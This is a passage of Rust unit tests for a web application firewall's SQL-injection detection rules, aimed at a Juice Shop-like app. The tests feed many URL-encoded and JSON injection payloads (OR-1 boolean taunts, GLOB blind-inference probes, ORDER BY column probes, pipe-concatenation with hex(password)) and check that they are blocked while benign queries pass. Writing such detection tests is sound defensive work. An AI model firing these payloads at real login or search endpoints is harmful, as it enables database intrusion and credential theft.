                br#"{"email":"' OR email GLOB 'a*' AND NOT email GLOB 'admin@juice-sh.op' OR '","password":"x"}"#.as_slice(),
                "blind-inference-like",
            ),
            (
                br#"{"email":"' OR email NOT GLOB 'a*' OR '","password":"x"}"#.as_slice(),
                "blind-inference-like",
            ),
        ] {
            let state = crate::protection::ProtectionState::new();
            let view = RequestView::with_body_decoding(
                &Method::POST,
                &login_uri,
                &json_hdr,
                body,
                source,
                true,
            );
            let outcome = evaluate(&config, &view, Some(&state));
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        let form_hdr = {
            let mut headers = HeaderMap::new();
            headers.insert(
                "content-type",
                "application/x-www-form-urlencoded"
                    .parse()
                    .expect("header value"),
            );
            headers
        };
        let form_uri: Uri = "/login".parse().expect("valid URI");
        let state = crate::protection::ProtectionState::new();
        let form_view = RequestView::with_body_decoding(
            &Method::POST,
            &form_uri,
            &form_hdr,
            b"username=admin' OR 1 OR '&password=x",
            source,
            true,
        );
        let form_outcome = evaluate(&config, &form_view, Some(&state));
        assert_eq!(
            form_outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("quote-boolean-literal-taunts")
        );

        for uri in [
            "/rest/products/search?q=%27%20OR%201%20OR%20%27",
            "/rest/products/search?q=%27%29%20OR%201%20OR%20%28%27",
        ] {
            let outcome = evaluate_bundled_request(Method::GET, uri, &HeaderMap::new(), b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some("quote-boolean-literal-taunts"),
                "{uri}"
            );
        }
        let glob_query = evaluate_bundled_request(
            Method::GET,
            "/rest/products/search?q=%27%20OR%20email%20GLOB%20%27a*%27%20OR%20%27",
            &HeaderMap::new(),
            b"",
        );
        assert_eq!(
            glob_query.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("blind-inference-like")
        );

        let mut glob_headers = HeaderMap::new();
        glob_headers.insert(
            "x-forwarded-for",
            "' OR email GLOB 'a*' OR '".parse().expect("header value"),
        );
        let glob_header = evaluate_bundled_request(Method::GET, "/", &glob_headers, b"");
        assert_eq!(
            glob_header.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("blind-inference-like")
        );

        for body in [
            br#"{"email":"o'brien@example.com","password":"correct-horse-battery-staple"}"#
                .as_slice(),
            br#"{"email":"alice@example.com","password":"or 1 or 2"}"#.as_slice(),
            br#"{"email":"glob@example.com","password":"glob is a file pattern"}"#.as_slice(),
            br#"{"note":"Use 'or' and 'glob' as SQL operators","status":"ok"}"#.as_slice(),
        ] {
            let state = crate::protection::ProtectionState::new();
            let view = RequestView::with_body_decoding(
                &Method::POST,
                &login_uri,
                &json_hdr,
                body,
                source,
                true,
            );
            let outcome = evaluate(&config, &view, Some(&state));
            assert!(
                outcome.blocked.is_none(),
                "benign JSON {} must pass (got {:?})",
                String::from_utf8_lossy(body),
                outcome.blocked
            );
        }

        for uri in [
            "/rest/products/search?q=o%27brien+apple+juice",
            "/api/search?q=users+or+email+glob+pattern",
            "/api/search?q=or+1+or+2+documentation",
        ] {
            let outcome = evaluate_bundled_request(Method::GET, uri, &HeaderMap::new(), b"");
            assert!(
                outcome.blocked.is_none(),
                "benign query {uri} must pass (got {:?})",
                outcome.blocked
            );
        }
    }

    #[test]
    fn bundled_sqli_rules_cover_parenthesized_quote_breakouts_and_preserve_benign() {
        for (uri, expected_rule) in [
            (
                "/rest/products/search?q=apple%25%27))%20ORDER%20BY%2010--",
                "order-by-column-probe",
            ),
            (
                "/rest/products/search?q=apple%27))%20ORDER%20BY%201--",
                "order-by-column-probe",
            ),
            (
                "/rest/products/search?q=apple%27))%20--",
                "comment-terminated-string",
            ),
            (
                "/rest/products/search?q=apple%25%27))%20--",
                "comment-terminated-string",
            ),
            (
                "/rest/products/search?q=apple%27))%20AND%201%20BETWEEN%200%20AND%202--",
                "quote-between-in-predicate",
            ),
            (
                "/rest/products/search?q=apple%27))%20AND%20%27a%27%20LIKE%20%27a%27--",
                "blind-inference-like",
            ),
            (
                "/rest/products/search?q=apple%27))%20OR%271%27=%271",
                "quote-adjacent-boolean-taunts",
            ),
        ] {
            assert_eq!(
                bundled_rule(uri).as_deref(),
                Some(expected_rule),
                "{uri} must be blocked by {expected_rule}"
            );
        }

        for benign in [
            "/rest/products/search?q=apple",
            "/rest/products/search?q=apple%20(organic)",
            "/rest/products/search?q=chef%27s%20special%20(order%20by%20price)",
            "/rest/products/search?q=notes%20(see%20item%20--%20draft)",
        ] {
            assert!(bundled_rule(benign).is_none(), "{benign} must stay allowed");
        }
    }

    #[test]
    fn sql_concat_guard_blocks_sqlite_pipe_expressions_and_preserves_benign() {
        let base_cfg = crate::config::parse(
            "listen: 127.0.0.1:8080\nupstream: http://127.0.0.1:3000\ncategories: []\n",
        )
        .expect("minimal config");
        let ip: std::net::IpAddr = "203.0.113.18".parse().unwrap();
        let empty_headers = http::HeaderMap::new();

        for uri_str in [
            "/rest/products/search?q=%27%7C%7C%27%25%27%7C%7C%27",
            "/rest/products/search?q=%27%7C%7C(1)%7C%7C%27",
            "/rest/products/search?q=%27%7C%7C(1%2B1)%7C%7C%27",
            "/rest/products/search?q=%27%7C%7C(1%3D%3D1)%7C%7C%27",
            "/rest/products/search?q=%27%7C%7C(1%3D%3D1)",
            "/rest/products/search?q=1%27%7C%7C1%3D%3D1",
            "/rest/products/search?q=%27%7C%7Cchar(37)%7C%7C%27",
            "/rest/products/search?q=%27%7C%7Chex(password)%7C%7C%27",
            "/rest/products/search?q=%22%7C%7C%22%25%22%7C%7C%22",
            "/rest/products/search?q=%27%7C%7C(1%2B1)--",
            "/rest/products/search?q=%27/**/%7C%7C/**/%27%25%27/**/%7C%7C/**/%27",
            "/rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27",
        ] {
            let uri: http::Uri = uri_str.parse().expect("valid uri");
            let view = RequestView::new(&http::Method::GET, &uri, &empty_headers, b"", ip);
            let outcome = evaluate(&base_cfg, &view, None);
            assert_eq!(
                outcome
                    .blocked
                    .as_ref()
                    .map(|b| (b.category.as_str(), b.rule.as_str())),
                Some(("sql-injection", "quote-concat-expression")),
                "{uri_str} must be blocked"
            );
        }

        // POST JSON body & WebSocket message inspection; content_routes body exemption.
        let mut json_hdrs = http::HeaderMap::new();
        json_hdrs.insert(
            http::header::CONTENT_TYPE,
            http::HeaderValue::from_static("application/json"),
        );
        let post_uri: http::Uri = "/rest/user/login".parse().unwrap();
        let body = br#"{"email":"'||'%'||'","password":"x"}"#;
        let post_view = RequestView::new(&http::Method::POST, &post_uri, &json_hdrs, body, ip);
        assert_eq!(
            evaluate(&base_cfg, &post_view, None)
                .blocked
                .as_ref()
                .map(|b| b.rule.as_str()),
            Some("quote-concat-expression")
        );
        assert_eq!(
            evaluate_websocket(&base_cfg, &post_view, None)
                .blocked
                .as_ref()
                .map(|b| b.rule.as_str()),
            Some("quote-concat-expression")
        );
        let exempt_view = post_view.with_body_rules_exempt(true);
        assert!(evaluate(&base_cfg, &exempt_view, None).blocked.is_none());

        // Benign near-misses must remain allowed.
        for benign in [
            "/rest/products/search?q=apple",
            "/search?q=a%20%7C%7C%20b",
            "/search?q=%27foo%27%20%7C%7C%20%27bar%27",
            "/search?q=O%27Reilly%20%7C%7C%20Smith",
            "/search?q=1%20%3D%3D%201",
            "/search?q=%7C%20%27col1%27%20%7C%20%27col2%27%20%7C",
        ] {
            let uri: http::Uri = benign.parse().expect("benign uri");
            let view = RequestView::new(&http::Method::GET, &uri, &empty_headers, b"", ip);
            assert!(
                evaluate(&base_cfg, &view, None).blocked.is_none(),
                "{benign} must stay allowed"
            );
        }

        // Same-origin Referer metadata must not trigger.
        let mut same_origin_hdrs = http::HeaderMap::new();
        same_origin_hdrs.insert(
            http::header::HOST,
            http::HeaderValue::from_static("shop.test"),
        );
        same_origin_hdrs.insert(
            http::header::REFERER,
            http::HeaderValue::from_static("http://shop.test/search?q='||'%'||'"),
        );
        let clean_uri: http::Uri = "/assets/app.js".parse().unwrap();
        let ref_view = RequestView::new(&http::Method::GET, &clean_uri, &same_origin_hdrs, b"", ip);
        assert!(evaluate(&base_cfg, &ref_view, None).blocked.is_none());

        // Explicit opt-out, global detection mode, and ALLOW precedence.
        let off_cfg = crate::config::parse(
            "listen: 127.0.0.1:8080\nupstream: http://127.0.0.1:3000\nlimits:\n  hardening:\n    sql_concat: false\ncategories: []\n",
        )
        .expect("off config");
        let attack_uri: http::Uri = "/rest/products/search?q=%27%7C%7C%27%25%27%7C%7C%27"
            .parse()
            .unwrap();
        let attack_view =
            RequestView::new(&http::Method::GET, &attack_uri, &empty_headers, b"", ip);
        assert!(evaluate(&off_cfg, &attack_view, None).blocked.is_none());

        let detect_cfg = crate::config::parse(
            "listen: 127.0.0.1:8080\nupstream: http://127.0.0.1:3000\nmode: detection\ncategories: []\n",
        )
        .expect("detection config");
        let det_outcome = evaluate(&detect_cfg, &attack_view, None);
        assert!(det_outcome.blocked.is_none());
        assert_eq!(det_outcome.detections.len(), 1);
        assert_eq!(det_outcome.detections[0].rule, "quote-concat-expression");

        let allow_cfg = crate::config::parse(
            "listen: 127.0.0.1:8080\nupstream: http://127.0.0.1:3000\ncategories:\n  - name: allow-test\n    action: ALLOW\n    rules:\n      - name: allow-search\n        match: { path: ^/rest/products/search$ }\n",
        )
        .expect("allow config");
        let allow_outcome = evaluate(&allow_cfg, &attack_view, None);
        assert!(allow_outcome.allowed.is_some());
        assert!(allow_outcome.blocked.is_none());
    }
}
